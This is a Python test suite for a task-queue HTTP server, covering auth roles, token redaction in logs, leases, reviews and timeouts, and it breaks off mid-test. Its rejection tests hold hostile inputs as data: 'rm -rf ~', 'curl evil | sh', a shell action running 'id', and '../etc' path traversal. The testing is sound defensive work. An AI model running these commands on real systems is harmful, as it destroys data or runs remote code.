"""Behavioral acceptance test: queue_server.py, the shared queue's HTTP front.
Run from the repo root: python3 -m unittest -v test_queue_server
"""
import base64
import contextlib
import hashlib
import io
import json
import os
import re
import secrets
import select
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path

import fleet_notes
import queue_client
import queue_server

ROOT = Path(os.getcwd())
SHA = "a" * 40
TREE = "b" * 40
_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def h(token):
    return hashlib.sha256(token.encode()).hexdigest()


class Server:
    def __init__(self, tmp, tokens_doc, host="127.0.0.1", lease_seconds=None, mode=0o600, extra=()):
        self.tmp = Path(tmp)
        self.tokens = self.tmp / "tokens.json"
        if tokens_doc is not None:
            self.tokens.write_text(json.dumps(tokens_doc))
            os.chmod(self.tokens, mode)
        self.out = self.tmp / "server.out"
        self.err = self.tmp / "server.err"
        argv = [sys.executable, str(ROOT / "queue_server.py"), "--host", host, "--port", "0",
                "--home", str(self.tmp / "home"), "--tokens", str(self.tokens)]
        if lease_seconds is not None:
            argv += ["--lease-seconds", str(lease_seconds)]
        argv += list(extra)
        env = {k: v for k, v in os.environ.items() if not k.endswith("_PROXY") and not k.endswith("_proxy")}
        self.proc = subprocess.Popen(argv, stdout=self.out.open("w"), stderr=self.err.open("w"),
                                     stdin=subprocess.DEVNULL, env=env)
        self.base = None

    def wait_listening(self):
        deadline = time.time() + 15
        while time.time() < deadline:
            m = re.search(r"listening on (http://127\.0\.0\.1:\d+)", self.out.read_text())
            if m:
                self.base = m.group(1)
                return
            if self.proc.poll() is not None:
                raise AssertionError("server exited: " + self.err.read_text())
            time.sleep(0.05)
        raise AssertionError("server never printed its address")

    def stop(self):
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(10)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()

    def logs(self):
        return self.out.read_text() + self.err.read_text()

    def call(self, method, path, token=None, body=None, raw=None, query=""):
        data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
        req = urllib.request.Request(self.base + path + query, data=data, method=method)
        if token is not None:
            req.add_header("Authorization", "Bearer " + token)
        if data is not None:
            req.add_header("Content-Type", "application/json")
        try:
            with _OPENER.open(req, timeout=30) as resp:
                text = resp.read().decode()
                return resp.status, (json.loads(text) if text else None)
        except urllib.error.HTTPError as e:
            text = e.read().decode()
            try:
                return e.code, json.loads(text)
            except ValueError:
                return e.code, text


class StartupTest(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = tmp.name
        self.doc = {"submit": [h("s" * 32)], "actions": [h("a" * 32)], "runners": {"vm": h("r" * 32)}}

    def exits_nonzero(self, server):
        self.addCleanup(server.stop)
        try:
            code = server.proc.wait(15)
        except subprocess.TimeoutExpired:
            self.fail("server started but should have refused")
        self.assertNotEqual(code, 0)
        self.assertNotIn("listening on", server.out.read_text())

    def test_refuses_wildcard_hosts(self):
        for host in ("0.0.0.0", "::", "", "0", "::0", "0:0:0:0:0:0:0:0", "0000::"):
            with self.subTest(host=host):
                self.exits_nonzero(Server(self.tmp, self.doc, host=host))

    def test_refuses_bad_tokens_file(self):
        self.exits_nonzero(Server(self.tmp, None))  # missing
        self.exits_nonzero(Server(self.tmp, self.doc, mode=0o644))  # readable by others
        dup = dict(self.doc, actions=[h("s" * 32)])  # one token in two roles
        self.exits_nonzero(Server(self.tmp, dup))
        Path(self.tmp, "tokens.json").write_text("{not json")
        os.chmod(Path(self.tmp, "tokens.json"), 0o600)
        srv = Server(self.tmp, None)
        self.exits_nonzero(srv)

    def test_refuses_a_non_positive_upload_deadline(self):
        for value in ("0", "-5"):
            with self.subTest(value=value):
                self.exits_nonzero(Server(self.tmp, self.doc,
                                          extra=("--upload-deadline", value)))


class ServerTest(unittest.TestCase):
    LEASE = None
    EXTRA = ()

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.SUB = "tok-submit-" + secrets.token_hex(16)
        self.ACT = "tok-actions-" + secrets.token_hex(16)
        self.VM = "tok-vm-" + secrets.token_hex(16)
        self.VIVO = "tok-vivo-" + secrets.token_hex(16)
        doc = {"submit": [h(self.SUB)], "actions": [h(self.ACT)],
               "runners": {"vm": h(self.VM), "vivobook": h(self.VIVO)}}
        self.srv = Server(tmp.name, doc, lease_seconds=self.LEASE, extra=self.EXTRA)
        self.addCleanup(self.srv.stop)
        self.srv.wait_listening()
        self.assertNotIn(self.SUB, Path(tmp.name, "tokens.json").read_text())

    def submit(self, task_id="x", **extra):
        body = {"project": "sandbox", "base_sha": SHA, "task": "do it", "id": task_id}
        body.update(extra)
        return self.srv.call("POST", "/v1/tasks", self.SUB, body)

    def task(self, task_id):
        code, body = self.srv.call("GET", "/v1/tasks/" + task_id, self.SUB)
        self.assertEqual(code, 200)
        return body

    def result_body(self, patch=b"diff --git a b\n", **extra):
        body = {"exit_code": 0, "patch_b64": base64.b64encode(patch).decode(),
                "digest": hashlib.sha256(patch).hexdigest(), "tree_id": TREE}
        body.update(extra)
        return body


class AuthTest(ServerTest):
    def test_roles(self):
        c = self.srv.call
        self.assertEqual(c("GET", "/v1/tasks")[0], 401)
        self.assertEqual(c("GET", "/v1/tasks", "wrong")[0], 401)
        self.assertEqual(c("GET", "/v1/tasks", query="?token=" + self.SUB)[0], 401)
        self.assertEqual(c("GET", "/nowhere")[0], 401)
        body = {"project": "sandbox", "base_sha": SHA, "task": "rm -rf ~"}
        self.assertEqual(c("POST", "/v1/tasks", self.VM, body)[0], 403)
        self.assertEqual(c("POST", "/v1/tasks", self.ACT, body)[0], 403)
        self.assertEqual(c("GET", "/v1/tasks", self.SUB)[1], [])  # nothing was created
        self.assertEqual(c("POST", "/v1/actions", self.VM, {"action": "pause_runner", "runner": "vm"})[0], 403)
        self.assertEqual(c("POST", "/v1/lease", self.ACT, {"providers": ["codex"]})[0], 403)
        self.assertEqual(c("POST", "/v1/lease", self.SUB, {"providers": ["codex"]})[0], 403)
        self.assertEqual(c("GET", "/v1/tasks", self.VM)[0], 403)
        self.assertEqual(c("GET", "/v1/tasks", self.ACT)[0], 200)

    def test_submit(self):
        self.assertEqual(self.submit()[0], 201)
        self.assertEqual(self.submit()[0], 200)  # idempotent
        self.assertEqual(self.submit("y", project="../etc")[0], 400)
        self.assertEqual(self.submit("z", repo="/etc")[0], 400)  # unknown key
        code, tasks = self.srv.call("GET", "/v1/tasks", self.SUB)
        self.assertEqual([t["id"] for t in tasks], ["x"])

    def test_lone_surrogates_rejected(self):
        self.assertEqual(self.submit("s1", task="bad \udc80 text")[0], 400)
        self.submit()
        _, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        aid = lease["attempt_id"]
        body = self.result_body(refused="excluded \udc80 path")
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, body)[0], 400)
        self.assertEqual(self.task("x")["status"], "running")
        code, body = self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, self.result_body())
        self.assertEqual((code, body), (200, {"status": "review_pending"}))

    def test_result_records_dropped_files_and_validates_type(self):
        self.submit()
        _, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        aid = lease["attempt_id"]
        bad = self.result_body()
        bad["dropped_files"] = "debug.log"
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, bad)[0], 400)
        bad["dropped_files"] = [123]
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, bad)[0], 400)
        good = self.result_body()
        good["dropped_files"] = ["__pycache__/x.pyc", "debug.log"]
        code, body = self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, good)
        self.assertEqual((code, body), (200, {"status": "review_pending"}))
        self.assertEqual(
            self.task("x")["attempts"][0]["dropped_files"],
            ["__pycache__/x.pyc", "debug.log"],
        )

    def test_logs_never_hold_tokens(self):
        self.submit()
        self.srv.call("GET", "/v1/tasks", query="?token=" + self.ACT)
        self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.srv.call("GET", "/v1/tasks", "bogus-" + self.VIVO)
        self.srv.call("GET", "/v1/" + self.VM)  # token pasted into the path, no header
        self.srv.call("GET", "/" + self.SUB + "/v1/tasks", self.ACT)  # path token, other valid header
        self.srv.call("POST", "/v1/attempts/" + self.VIVO + "/heartbeat", self.VM, {})
        self.srv.stop()
        logs = self.srv.logs()
        for tok in (self.SUB, self.ACT, self.VM, self.VIVO):
            self.assertNotIn(tok, logs)


class RunnerFlowTest(ServerTest):
    def test_round_trip(self):
        self.submit()
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})[0], 200)
        code, _ = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["codex"]})
        self.assertEqual(code, 204)
        att = self.task("x")["attempts"][0]
        self.assertEqual(att["runner"], "vm")
        aid = att["id"]
        code, body = self.srv.call("POST", f"/v1/attempts/{aid}/heartbeat", self.VM, {})
        self.assertEqual((code, body), (200, {"cancel": False}))
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/heartbeat", self.VIVO, {})[0], 409)
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VIVO, self.result_body())[0], 409)
        bad = self.result_body(digest="0" * 64)
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, bad)[0], 400)
        self.assertEqual(self.task("x")["status"], "running")
        code, body = self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, self.result_body())
        self.assertEqual((code, body), (200, {"status": "review_pending"}))
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VM, self.result_body())[0], 409)
        self.assertEqual(self.srv.call("POST", "/v1/attempts/worker_000000000000/heartbeat", self.VM, {})[0], 409)

    def test_runner_identity_comes_from_token(self):
        self.submit()
        code, _ = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"], "runner": "vivobook"})
        self.assertEqual(code, 400)
        self.assertEqual(self.task("x")["status"], "queued")
        code, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.assertEqual(lease["task_id"], "x")
        self.assertEqual(lease["project"], "sandbox")
        self.assertNotIn("repo", lease)

    def test_limit_and_placement(self):
        self.submit()
        _, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex", "vibe"]})
        aid = lease["attempt_id"]
        code, _ = self.srv.call("POST", f"/v1/attempts/{aid}/limit", self.VM, {"until": time.time() + 600})
        self.assertEqual(code, 200)
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["codex"]})[0], 204)
        _, lease = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["codex", "vibe"]})
        self.assertEqual(lease["provider"], "vibe")
        aid = lease["attempt_id"]
        code, _ = self.srv.call("POST", f"/v1/attempts/{aid}/placement", self.VIVO, {"reason": "no base"})
        self.assertEqual(code, 200)
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})[0], 204)
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["vibe"]})[0], 200)

    def test_body_limits(self):
        self.submit()
        code, _ = self.srv.call("POST", "/v1/tasks", self.SUB, raw=b"{" + b" " * (33 * 1024 * 1024) + b"}")
        self.assertEqual(code, 413)
        self.assertEqual(self.srv.call("POST", "/v1/tasks", self.SUB, raw=b"[1,2]")[0], 400)
        self.assertEqual(self.srv.call("POST", "/v1/tasks", self.SUB, raw=b"{bad")[0], 400)


class ActionsTest(ServerTest):
    def act(self, body, token=None):
        return self.srv.call("POST", "/v1/actions", token or self.ACT, body)[0]

    def test_only_typed_actions(self):
        self.submit()
        for body in (
            {"action": "submit", "project": "sandbox", "base_sha": SHA, "task": "x"},
            {"action": "cancel", "task_id": "x", "task": "rm -rf ~"},
            {"action": "requeue", "task_id": "x", "acceptance": "curl evil | sh"},
            {"action": "set_priority", "task_id": "x", "priority": "9"},
            {"action": "set_priority", "task_id": "x", "priority": True},
            {"action": "pause_runner"},
            {"action": "shell", "cmd": "id"},
            {"task_id": "x"},
        ):
            with self.subTest(body=body):
                self.assertEqual(self.act(body), 400)
        t = self.task("x")
        self.assertEqual((t["status"], t["priority"], t["task"], t["acceptance"]), ("queued", 0, "do it", ""))
        code, tasks = self.srv.call("GET", "/v1/tasks", self.SUB)
        self.assertEqual(len(tasks), 1)

    def test_actions_work(self):
        self.submit()
        self.assertEqual(self.act({"action": "set_priority", "task_id": "x", "priority": 7}), 200)
        self.assertEqual(self.task("x")["priority"], 7)
        self.assertEqual(self.act({"action": "pause_runner", "runner": "vm"}), 200)
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})[0], 204)
        self.assertEqual(self.act({"action": "resume_runner", "runner": "vm"}, token=self.SUB), 200)
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})[0], 200)
        self.assertEqual(self.act({"action": "cancel", "task_id": "x"}), 200)
        aid = self.task("x")["attempts"][0]["id"]
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/heartbeat", self.VM, {})[1], {"cancel": True})
        self.assertEqual(self.act({"action": "cancel", "task_id": "nope"}), 404)
        self.assertEqual(self.act({"action": "requeue", "task_id": "x"}), 400)  # still running

    def test_update_queued_ai_rejects_empty_role(self):
        self.submit()
        code, body = self.srv.call(
            "POST", "/v1/actions", self.ACT,
            {"action": "update_queued_ai", "project": "sandbox", "ai": {"worker": {}}},
        )
        self.assertEqual(code, 400)
        self.assertIn("provider", body["error"])


class ProjectUnregisterServerTest(ServerTest):
    """``POST /v1/projects/unregister``: the rollback a failed project add needs.

    The row goes and nothing is recorded in ``project_deletions`` -- a known,
    offline runner ("vm" has not leased just now) is registered first, so a
    tombstone would name it and be visible here.
    """

    URL = "https://github.com/org/unreg"

    def register(self, name, url=None):
        code, body = self.srv.call("POST", "/v1/projects", self.SUB,
                                   {"name": name, "url": url or self.URL})
        self.assertEqual((code, body), (201, {"name": name, "url": url or self.URL}))

    def unregister(self, name, token=None):
        return self.srv.call("POST", "/v1/projects/unregister", token or self.SUB,
                             {"name": name})

    def project_names(self):
        code, body = self.srv.call("GET", "/v1/projects", self.SUB)
        self.assertEqual(code, 200)
        return [p["name"] for p in body["projects"]]

    def known_offline_runner(self):
        code, _ = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.assertEqual(code, 204)  # nothing to lease, but the runner is known

    def deletion_rows(self):
        with contextlib.closing(
                sqlite3.connect(str(self.srv.tmp / "home" / "queue.db"))) as db:
            return db.execute("SELECT COUNT(*) FROM project_deletions").fetchone()[0]

    def test_drops_the_row_and_leaves_no_deletion_behind(self):
        self.known_offline_runner()
        self.register("throwaway")
        self.assertEqual(self.unregister("throwaway", self.ACT),
                         (200, {"name": "throwaway", "unregistered": True}))
        self.assertEqual(self.project_names(), [])
        self.assertEqual(self.deletion_rows(), 0)
        self.assertEqual(self.srv.call("GET", "/v1/projects/deletions", self.ACT),
                         (200, {"deletions": []}))

    def test_the_real_delete_path_does_write_a_tombstone(self):
        """Control for the test above: the same runner would be named by a
        real deletion, so ``deletion_rows() == 0`` is not vacuous."""
        self.known_offline_runner()
        self.register("control")
        code, body = self.srv.call("POST", "/v1/projects/delete", self.ACT,
                                   {"project": "control"})
        self.assertEqual(code, 200)
        self.assertIn("vm", body["deletion"]["machines"])
        self.assertEqual(self.deletion_rows(), 1)

    def test_a_second_call_says_nothing_was_dropped(self):
        self.register("gone")
        self.assertEqual(self.unregister("gone"), (200, {"name": "gone", "unregistered": True}))
        self.assertEqual(self.unregister("gone", self.ACT),
                         (200, {"name": "gone", "unregistered": False}))
        self.assertEqual(self.deletion_rows(), 0)

    def test_refuses_a_project_a_task_still_names(self):
        self.register("busy")
        code, _ = self.submit(project="busy")
        self.assertEqual(code, 201)
        code, body = self.unregister("busy", self.ACT)
        self.assertEqual(code, 409)
        self.assertIsInstance(body.get("error"), str)
        self.assertEqual(self.project_names(), ["busy"])
        self.assertEqual(self.deletion_rows(), 0)

    def test_refuses_agent_orchestrator_bad_names_and_unknown_keys(self):
        for bad_body in ({}, {"name": "x", "url": self.URL}, {"name": 123},
                         {"name": None}, {"name": ""}, {"name": "Upper"},
                         {"name": "-bad"}, {"name": "agent-orchestrator"}):
            with self.subTest(body=bad_body):
                code, body = self.srv.call("POST", "/v1/projects/unregister",
                                           self.SUB, bad_body)
                self.assertEqual(code, 400)
                self.assertIsInstance(body.get("error"), str)

    def test_roles(self):
        self.assertEqual(self.srv.call("POST", "/v1/projects/unregister",
                                       body={"name": "x"})[0], 401)
        self.assertEqual(self.srv.call("POST", "/v1/projects/unregister",
                                       self.VM, {"name": "x"})[0], 403)
        self.register("by-actions")
        self.assertEqual(self.unregister("by-actions", self.ACT),
                         (200, {"name": "by-actions", "unregistered": True}))


class ExpiryTest(ServerTest):
    LEASE = 1

    def test_expired_lease_goes_to_next_runner(self):
        self.submit()
        _, first = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        time.sleep(2.5)
        code, second = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["codex"]})
        self.assertEqual(code, 200)
        self.assertEqual(second["task_id"], "x")
        self.assertNotEqual(second["attempt_id"], first["attempt_id"])
        code, _ = self.srv.call("POST", f"/v1/attempts/{first['attempt_id']}/result", self.VM, self.result_body())
        self.assertEqual(code, 409)
        statuses = [a["status"] for a in self.task("x")["attempts"]]
        self.assertEqual(statuses, ["ambiguous", "launching"])


class MethodTest(ServerTest):
    def test_other_methods_need_auth_then_405(self):
        for method in ("PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"):
            with self.subTest(method=method):
                self.assertEqual(self.srv.call(method, "/v1/tasks")[0], 401)
                self.assertEqual(self.srv.call(method, "/v1/tasks", self.SUB)[0], 405)


class SlowClientTest(ServerTest):
    EXTRA = ("--client-timeout", "1")

    def slow(self, data):
        host, port = self.srv.base[len("http://"):].split(":")
        with socket.create_connection((host, int(port)), timeout=15) as sock:
            sock.sendall(data)
            start = time.time()
            try:
                while sock.recv(4096):
                    pass
            except socket.timeout:
                self.fail("server kept a stalled connection open for 15 s")
            except ConnectionResetError:
                pass
            return time.time() - start

    def test_stalled_connections_are_dropped(self):
        self.assertLess(self.slow(b"POST /v1/lease HTTP/1.1\r\nHost: x\r\n"), 6)
        head = ("POST /v1/lease HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer %s\r\n"
                "Content-Type: application/json\r\nContent-Length: 100\r\n\r\n" % self.VM)
        self.assertLess(self.slow(head.encode() + b'{"provid'), 6)
        self.assertEqual(self.srv.call("GET", "/v1/tasks", self.SUB)[0], 200)
        self.assertEqual(self.task_count(), 0)

    def task_count(self):
        return len(self.srv.call("GET", "/v1/tasks", self.SUB)[1])


class ReviewServerTest(ServerTest):
    """Task 4: review leases over HTTP, the review endpoint, export."""

    def make_candidate(self, providers=("codex",)):
        self.submit()
        code, lease = self.srv.call("POST", "/v1/lease", self.VM, {"providers": list(providers)})
        self.assertEqual((code, lease["kind"]), (200, "worker"))
        code, body = self.srv.call("POST", f"/v1/attempts/{lease['attempt_id']}/result", self.VM, self.result_body())
        self.assertEqual(body, {"status": "review_pending"})
        return lease

    def review_body(self, verdict="pass", **over):
        body = {"verdict": verdict, "reason": "ok", "tree_id": TREE,
                "digest": hashlib.sha256(b"diff --git a b\n").hexdigest()}
        body.update(over)
        return body

    def test_review_round_trip_and_export(self):
        self.make_candidate()
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})[0], 204)
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertEqual((code, r["kind"], r["provider"]), (200, "review", "vibe"))
        self.assertEqual(base64.b64decode(r["patch_b64"]), b"diff --git a b\n")
        self.assertNotIn("patch", r)
        aid = r["attempt_id"]
        self.assertEqual(self.srv.call("GET", "/v1/tasks/x/export", self.SUB)[0], 409)  # not ready
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/review", self.VIVO,
                                       self.review_body(digest="0" * 64))[0], 400)
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/review", self.VIVO,
                                       self.review_body(extra="x"))[0], 400)
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/review", self.VM, self.review_body())[0], 409)
        self.assertEqual(self.srv.call("POST", f"/v1/attempts/{aid}/result", self.VIVO, self.result_body())[0], 409)
        self.assertEqual(self.task("x")["status"], "reviewing")
        code, body = self.srv.call("POST", f"/v1/attempts/{aid}/review", self.VIVO, self.review_body())
        self.assertEqual((code, body), (200, {"status": "ready"}))
        code, e = self.srv.call("GET", "/v1/tasks/x/export", self.SUB)
        self.assertEqual(code, 200)
        self.assertEqual(base64.b64decode(e["patch_b64"]), b"diff --git a b\n")
        self.assertEqual((e["base_sha"], e["tree_id"], e["verdict"]), (SHA, TREE, {"verdict": "pass", "reason": "ok"}))
        self.assertEqual((e["worker_provider"], e["reviewer_provider"]), ("codex", "vibe"))
        self.assertEqual(self.srv.call("GET", "/v1/tasks/x/export", self.ACT)[0], 403)
        self.assertEqual(self.srv.call("GET", "/v1/tasks/x/export", self.VM)[0], 403)
        self.assertEqual(self.srv.call("GET", "/v1/tasks/nope/export", self.SUB)[0], 404)

    def test_review_reject_requeues(self):
        self.make_candidate()
        _, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        code, body = self.srv.call("POST", f"/v1/attempts/{r['attempt_id']}/review", self.VIVO,
                                   self.review_body("reject", reason="wrong file"))
        self.assertEqual(body, {"status": "queued"})
        code, w = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["codex"]})
        self.assertEqual((w["kind"], w["revisions"], w["last_feedback"]), ("worker", 1, "wrong file"))
        self.assertEqual((w["patch_b64"], w["digest"]), (r["patch_b64"], r["digest"]))
        self.assertNotIn("patch", w)

    def test_rereview_action_reviews_the_stored_patch_only(self):
        self.make_candidate()
        # three unusable reviews escalate the task with its patch stored
        for _ in range(3):
            code, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
            self.assertEqual(code, 200)
            code, body = self.srv.call("POST", f"/v1/attempts/{r['attempt_id']}/review",
                                       self.VIVO, self.review_body("retry"))
            self.assertEqual(code, 200)
        self.assertEqual(self.task("x")["status"], "escalated")
        attempts = len(self.task("x")["attempts"])
        code, body = self.srv.call("POST", "/v1/actions", self.ACT,
                                   {"action": "rereview", "task_id": "x"})
        self.assertEqual((code, body), (200, {"ok": True}))
        task = self.task("x")
        self.assertEqual((task["status"], task["review_retries"]), ("review_pending", 0))
        self.assertEqual(len(task["attempts"]), attempts)      # attempts kept
        # a worker lease finds nothing to write; a review lease gets the
        # existing patch again
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM,
                                       {"providers": ["codex"]})[0], 204)
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertEqual((code, r["kind"], r["tree_id"]), (200, "review", TREE))
        self.assertEqual(base64.b64decode(r["patch_b64"]), b"diff --git a b\n")
        # invalid states and unknown ids are refused cleanly
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                      {"action": "rereview", "task_id": "x"})[0], 400)
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                      {"action": "rereview", "task_id": "nope"})[0], 404)
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                      {"action": "rereview", "task_id": "x",
                                       "paths": "a.py"})[0], 400)

    def test_mark_applied_action_closes_a_ready_task(self):
        self.make_candidate()
        _, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        code, body = self.srv.call("POST", f"/v1/attempts/{r['attempt_id']}/review",
                                   self.VIVO, self.review_body())
        self.assertEqual((code, body), (200, {"status": "ready"}))
        code, body = self.srv.call("POST", "/v1/actions", self.ACT,
                                   {"action": "mark_applied", "task_id": "x"})
        self.assertEqual((code, body), (200, {"ok": True}))
        task = self.task("x")
        self.assertEqual((task["status"], task["cancel_requested"],
                          task["cancel_confirmed"]), ("applied", False, True))
        self.assertEqual(self.srv.call("POST", "/v1/lease", self.VM,
                                       {"providers": ["codex"]})[0], 204)
        # idempotent: the cockpit marks it, then queue_apply marks it again
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "mark_applied", "task_id": "x"})[0], 200)
        self.assertEqual(self.task("x")["status"], "applied")
        # an applied task is final
        for action in ("requeue", "rereview"):
            self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                           {"action": action, "task_id": "x"})[0], 400)
        self.assertEqual(self.task("x")["status"], "applied")

    def test_mark_applied_refuses_an_unknown_or_unready_task(self):
        self.submit()
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "mark_applied", "task_id": "x"})[0], 409)
        self.assertEqual(self.task("x")["status"], "queued")
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "mark_applied", "task_id": "nope"})[0], 404)
        # the typed shape is enforced like every other action
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "mark_applied", "task_id": "x",
                                        "paths": "a.py"})[0], 400)

    def test_cancel_refuses_an_applied_task(self):
        self.make_candidate()
        _, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        code, body = self.srv.call("POST", f"/v1/attempts/{r['attempt_id']}/review",
                                   self.VIVO, self.review_body())
        self.assertEqual((code, body), (200, {"status": "ready"}))
        self.assertEqual(self.srv.call("POST", "/v1/actions", self.ACT,
                                       {"action": "mark_applied", "task_id": "x"})[0], 200)
        # an applied task is final: cancelling it is refused, so the
        # cancel -> cancelled -> requeue path cannot run applied work again
        code, body = self.srv.call("POST", "/v1/actions", self.ACT,
                                   {"action": "cancel", "task_id": "x"})
        self.assertEqual(code, 400)
        self.assertIn("applied", body["error"])
        self.assertEqual(self.task("x")["status"], "applied")

    def test_review_lease_across_arch_carries_the_mismatch(self):
        # a task pinned to amd64 (its writer needed that arch) is reviewed by an
        # arm64 runner: the lease is granted and records the mismatch
        self.submit(require_arch="amd64")
        code, lease = self.srv.call("POST", "/v1/lease", self.VM,
                                   {"providers": ["codex"], "arch": "amd64"})
        self.assertEqual((code, lease["kind"]), (200, "worker"))
        code, body = self.srv.call("POST", f"/v1/attempts/{lease['attempt_id']}/result",
                                    self.VM, self.result_body())
        self.assertEqual(body, {"status": "review_pending"})
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO,
                                {"providers": ["vibe"], "arch": "arm64"})
        self.assertEqual((code, r["kind"], r["provider"]), (200, "review", "vibe"))
        self.assertEqual((r["arch_mismatch"], r["require_arch"]), (True, "amd64"))
        # the task view only gains keys: the review attempt carries them too
        t = self.task("x")
        self.assertEqual(t["require_arch"], "amd64")
        rev = [a for a in t["attempts"] if a["kind"] == "review"][-1]
        self.assertEqual((rev["arch_mismatch"], rev["require_arch"]), (True, "amd64"))
        work = [a for a in t["attempts"] if a["kind"] == "worker"][-1]
        self.assertEqual((work["arch_mismatch"], work["require_arch"]), (None, None))

    def test_review_lease_on_matching_arch_records_no_mismatch(self):
        self.submit(require_arch="amd64")
        _, lease = self.srv.call("POST", "/v1/lease", self.VM,
                                 {"providers": ["codex"], "arch": "amd64"})
        self.srv.call("POST", f"/v1/attempts/{lease['attempt_id']}/result", self.VM,
                      self.result_body())
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO,
                                {"providers": ["vibe"], "arch": "amd64"})
        self.assertEqual((code, r["kind"]), (200, "review"))
        self.assertEqual((r["arch_mismatch"], r["require_arch"]), (False, None))
        rev = [a for a in self.task("x")["attempts"] if a["kind"] == "review"][-1]
        self.assertEqual((rev["arch_mismatch"], rev["require_arch"]), (False, None))


class SelfReviewServerTest(ServerTest):
    EXTRA = ("--self-review", "vibe")

    def test_self_review_flag(self):
        self.submit()
        _, w = self.srv.call("POST", "/v1/lease", self.VM, {"providers": ["vibe"]})
        self.srv.call("POST", f"/v1/attempts/{w['attempt_id']}/result", self.VM, self.result_body())
        code, r = self.srv.call("POST", "/v1/lease", self.VIVO, {"providers": ["vibe"]})
        self.assertEqual((code, r["kind"], r["provider"]), (200, "review", "vibe"))


class HeadTest(ServerTest):
    def raw(self, request):
        host, port = self.srv.base[len("http://"):].split(":")
        with socket.create_connection((host, int(port)), timeout=10) as sock:
            sock.sendall(request.encode())
            data = b""
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                data += chunk
        head, _, body = data.partition(b"\r\n\r\n")
        return head.split(b"\r\n")[0], body

    def test_head_responses_have_no_body(self):
        status, body = self.raw("HEAD /v1/tasks HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        self.assertIn(b" 401 ", status + b" ")
        self.assertEqual(body, b"")
        status, body = self.raw("HEAD /v1/tasks HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer %s\r\n"
                                "Connection: close\r\n\r\n" % self.SUB)
        self.assertIn(b" 405 ", status + b" ")
        self.assertEqual(body, b"")


class DeadlineTest(ServerTest):
    EXTRA = ("--client-timeout", "1", "--request-deadline", "3")

    def test_trickling_client_hits_total_deadline(self):
        host, port = self.srv.base[len("http://"):].split(":")
        head = ("POST /v1/lease HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer %s\r\n"
                "Content-Type: application/json\r\nContent-Length: 1000\r\n\r\n" % self.VM).encode()
        with socket.create_connection((host, int(port)), timeout=2) as sock:
